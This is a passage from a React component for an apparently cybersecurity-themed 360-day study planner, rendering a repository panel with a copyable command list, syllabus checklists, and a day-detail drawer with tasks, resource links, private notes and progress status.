                        <Shield className="w-3.5 h-3.5" />
                        360-DAY STUDY FOCUS
                      </h4>
                      <p className="text-xs text-slate-700 leading-normal font-medium">{activeRepo.alignment}</p>
                    </div>

                    {/* Resources */}
                    <div>
                      <h4 className="text-xs font-bold text-slate-400 uppercase tracking-wider mb-3">RECOMMENDED SITES & TOOLS</h4>
                      <div className="space-y-2">
                        {activeRepo.resources.map((res, i) => (
                          <a
                            key={i}
                            href={res.url}
                            target="_blank"
                            rel="noopener noreferrer"
                            className="flex items-center justify-between p-3 rounded-lg border border-slate-200 bg-slate-50 hover:bg-slate-100 transition select-none"
                          >
                            <span className="text-xs font-semibold text-slate-700">{res.name}</span>
                            <span className="text-[10px] bg-slate-200 text-slate-600 font-bold px-2 py-0.5 rounded">
                              {res.badge}
                            </span>
                          </a>
                        ))}
                      </div>
                    </div>
                  </div>

                  {/* Syllabus Outline & Command Reference column */}
                  <div className="lg:col-span-2 space-y-6 lg:border-l lg:border-slate-100 lg:pl-8">
                    <div>
                      <h4 className="text-xs font-bold text-slate-400 uppercase tracking-wider mb-3">Key Syllabus & Core Concepts Checklist</h4>
                      <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
                        {activeRepo.keyTopics.map((topic, index) => (
                          <div key={index} className="flex gap-2.5 items-start p-3 bg-slate-50 border border-slate-100 rounded-lg">
                            <span className="text-blue-600 font-black text-xs mt-0.5">✓</span>
                            <span className="text-xs text-slate-600 font-medium leading-normal">{topic}</span>
                          </div>
                        ))}
                      </div>
                    </div>

                    {/* Commands section list (If applicable) */}
                    <div>
                      <h4 className="text-xs font-bold text-slate-400 uppercase tracking-wider mb-3">Practical Hacker Command Manual</h4>
                      <p className="text-xs text-slate-500 mb-3 leading-relaxed">
                        Learn, analyze, and test these fundamental shell configurations in your lab environments. Click copy to copy directly to your workbench clipboard.
                      </p>
                      
                      <div className="space-y-4">
                        {activeRepo.commands.map((c, idx) => {
                          const isCopied = copiedText === `${activeRepo.id}-${idx}`;
                          return (
                            <div key={idx} className="space-y-1.5">
                              <span className="block text-[10px] text-slate-400 uppercase tracking-wider font-bold">
                                {idx + 1}. {c.desc}
                              </span>
                              <div className="bg-slate-900 rounded-lg p-3 flex justify-between items-center gap-3 border border-slate-800">
                                <code className="text-xs text-emerald-400 font-mono select-all overflow-x-auto whitespace-nowrap block w-full pr-4 py-0.5 scrollbar-thin">
                                  {c.cmd}
                                </code>
                                <button
                                  onClick={() => handleCopyCommand(c.cmd, `${activeRepo.id}-${idx}`)}
                                  className={`text-[10px] font-bold px-2 py-1 rounded cursor-pointer transition shrink-0 uppercase tracking-wider flex items-center gap-1 ${
                                    isCopied 
                                      ? "bg-emerald-500/20 text-emerald-400" 
                                      : "bg-white/10 hover:bg-white/20 text-slate-300"
                                  }`}
                                >
                                  <Copy className="w-3 h-3" />
                                  {isCopied ? "Copied!" : "Copy"}
                                </button>
                              </div>
                            </div>
                          );
                        })}
                      </div>
                    </div>
                  </div>
                </div>
              );
            })()}
          </div>
        )}

        {/* Detailed Day Modal Drawer Overlay */}
        {selectedDay && (
          <div id="day-detail-drawer" className="fixed inset-0 bg-slate-900/60 flex items-center justify-center z-50 p-4 animate-fade-in">
            <div className="bg-white rounded-2xl w-full max-w-2xl overflow-hidden shadow-2xl border border-slate-200 max-h-[90vh] flex flex-col">
              {/* Drawer Header */}
              <div className="bg-slate-900 text-white p-6 flex justify-between items-center">
                <div>
                  <div className="flex items-center gap-2 mb-1.5">
                    <span className="bg-blue-600 text-white px-2.5 py-0.5 rounded text-xs font-bold">Day {selectedDay.day}</span>
                    <span className="text-xs text-slate-400 font-medium">WEEK {selectedDay.week} • {selectedDay.phaseId}</span>
                  </div>
                  <h3 className="text-lg md:text-xl font-bold tracking-tight">{selectedDay.topic}</h3>
                </div>
                <button 
                  onClick={() => setSelectedDay(null)}
                  className="text-slate-400 hover:text-white bg-slate-800 hover:bg-slate-700 w-9 h-9 rounded-full flex items-center justify-center transition cursor-pointer font-bold text-lg"
                >
                  ✕
                </button>
              </div>

              {/* Drawer Body Scroll */}
              <div className="p-6 md:p-8 overflow-y-auto space-y-6 flex-1 text-sm text-slate-800">
                <div>
                  <h4 className="text-xs font-bold text-slate-400 uppercase tracking-wider mb-2">Technical Study Tasks Checklist</h4>
                  <ul className="space-y-2">
                    {selectedDay.tasks.filter(t => t.trim() !== "").map((task, tkIdx) => (
                      <li key={tkIdx} className="flex gap-3 items-start bg-slate-50 p-3 rounded-lg border border-slate-200">
                        <span className="text-blue-600 font-bold mt-0.5">{tkIdx + 1}.</span>
                        <span className="text-slate-700 leading-relaxed font-medium">{task}</span>
                      </li>
                    ))}
                  </ul>
                </div>

                <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                  <div>
                    <h4 className="text-xs font-bold text-slate-400 uppercase tracking-wider mb-1.5">Primary Free Resource</h4>
                    <a 
                      href={selectedDay.primaryRes.split(" | ")[1]}
                      target="_blank"
                      rel="noopener noreferrer"
                      className="inline-flex items-center gap-1.5 text-blue-600 hover:text-blue-800 hover:underline font-semibold"
                    >
                      {selectedDay.primaryRes.split(" | ")[0]}
                      <ExternalLink className="w-3.5 h-3.5" />
                    </a>
                  </div>

                  <div>
                    <h4 className="text-xs font-bold text-slate-400 uppercase tracking-wider mb-1.5">Secondary Free Resource</h4>
                    <a 
                      href={selectedDay.secondaryRes.split(" | ")[1]}
                      target="_blank"
                      rel="noopener noreferrer"
                      className="inline-flex items-center gap-1.5 text-blue-600 hover:text-blue-800 hover:underline font-semibold"
                    >
                      {selectedDay.secondaryRes.split(" | ")[0]}
                      <ExternalLink className="w-3.5 h-3.5" />
                    </a>
                  </div>
                </div>

                <div className="p-4 bg-blue-50/50 rounded-xl border border-blue-100 flex items-start gap-3">
                  <Award className="w-5 h-5 text-blue-600 mt-0.5 shrink-0" />
                  <div>
                    <h4 className="text-xs font-bold text-blue-600 uppercase tracking-wider mb-0.5">Estimated Day Outcome</h4>
                    <p className="text-slate-700 leading-normal">{selectedDay.outcome}</p>
                  </div>
                </div>

                {/* Community Companion Reference Check */}
                {(() => {
                  const matchingRepos = masteryRepos.filter(repo => repo.linkedPhases.includes(selectedDay.phaseId));
                  if (matchingRepos.length === 0) return null;
                  return (
                    <div className="p-4 bg-slate-900/5 rounded-xl border border-slate-200 space-y-2.5">
                      <h4 className="text-xs font-bold text-slate-500 uppercase tracking-wider flex items-center gap-1.5">
                        <Github className="w-4 h-4 text-slate-600" />
                        Community Companion Study Repos
                      </h4>
                      <p className="text-xs text-slate-600">The following popular companion roadmaps align perfectly with this day's curriculum focus. Jump into the command suites below:</p>
                      <div className="grid grid-cols-1 sm:grid-cols-2 gap-2">
                        {matchingRepos.map(repo => (
                          <div key={repo.id} className="bg-white p-2.5 rounded-lg border border-slate-200 flex flex-col justify-between items-start gap-1">
                            <div>
                              <span className="font-bold text-xs text-slate-800">{repo.name}</span>
                              {repo.creator && (
                                <span className="block text-[10px] text-slate-500 font-medium">
                                  by {repo.creator.split(" (")[0]}
                                </span>
                              )}
                              <span className="block text-[10px] text-slate-400 font-mono mt-0.5">@{repo.repoPath}</span>
                            </div>
                            <div className="flex gap-2 mt-2 w-full">
                              <a 
                                href={repo.url} 
                                target="_blank" 
                                rel="noopener noreferrer" 
                                className="text-[10px] bg-slate-100 hover:bg-slate-200 text-slate-700 font-semibold py-1 px-2 rounded flex items-center gap-1"
                              >
                                <ExternalLink className="w-3 h-3" />
                                GitHub
                              </a>
                              <button 
                                onClick={() => {
                                  setActiveTab("github-vault");
                                  setSelectedRepoId(repo.id);
                                  setSelectedDay(null);
                                }}
                                className="text-[10px] bg-blue-600 hover:bg-blue-700 text-white font-semibold py-1 px-2 rounded flex items-center gap-1 cursor-pointer transition-colors"
                              >
                                <Terminal className="w-3 h-3" />
                                Study in Suite
                              </button>
                            </div>
                          </div>
                        ))}
                      </div>
                    </div>
                  );
                })()}

                {/* Personal Notes Section */}
                <div className="space-y-2 pt-4 border-t border-slate-100">
                  <div className="flex justify-between items-center">
                    <h4 className="text-xs font-bold text-slate-400 uppercase tracking-wider">My Private Study Notes (Auto-saved)</h4>
                    <span className="text-xs text-slate-400 italic">Saved to LocalBrowser</span>
                  </div>
                  <textarea
                    rows={4}
                    value={notes[selectedDay.day] || ""}
                    onChange={e => handleNotesChange(selectedDay.day, e.target.value)}
                    placeholder="Document command outputs, commands setups, concepts reviews, or questions to revisit relative to today's topic..."
                    className="w-full p-3 border border-slate-200 rounded-lg text-sm bg-slate-50 placeholder-slate-400 focus:outline-none focus:ring-1 focus:ring-blue-500 focus:border-blue-500"
                  />
                </div>
              </div>

              {/* Drawer Footer controls */}
              <div className="bg-slate-50 border-t border-slate-200 p-4 flex justify-between items-center">
                <div className="text-xs text-slate-400 font-medium">
                  Difficulty: <strong className="text-slate-700">{selectedDay.difficulty}</strong> • Est: {selectedDay.hours} hrs
                </div>
                <div className="flex gap-2">
                  <button 
                    onClick={() => {
                      toggleStatus(selectedDay.day);
                    }}
                    className={`px-4 py-2 text-xs font-semibold rounded-lg transition border cursor-pointer ${
                      completedDays[selectedDay.day] === "✅"
                        ? "bg-emerald-600 hover:bg-emerald-700 text-white border-transparent"
                        : (completedDays[selectedDay.day] === "⏳"
                          ? "bg-amber-100 hover:bg-amber-200 border-amber-300 text-amber-700"
                          : "bg-white hover:bg-slate-50 border-slate-200 text-slate-600")
                    }`}
                  >
                    Status: {completedDays[selectedDay.day] === "✅" ? "✓ Completed" : (completedDays[selectedDay.day] === "⏳" ? "⏳ In Progress" : "+ Mark Active")}
                  </button>
                  <button 
                    onClick={() => setSelectedDay(null)}
                    className="px-4 py-2 bg-slate-900 hover:bg-slate-800 text-white text-xs font-semibold rounded-lg cursor-pointer transition"
                  >
                    Close Drawer
                  </button>
                </div>
              </div>
            </div>
          </div>
        )}
      </main>
    </div>
  );
}
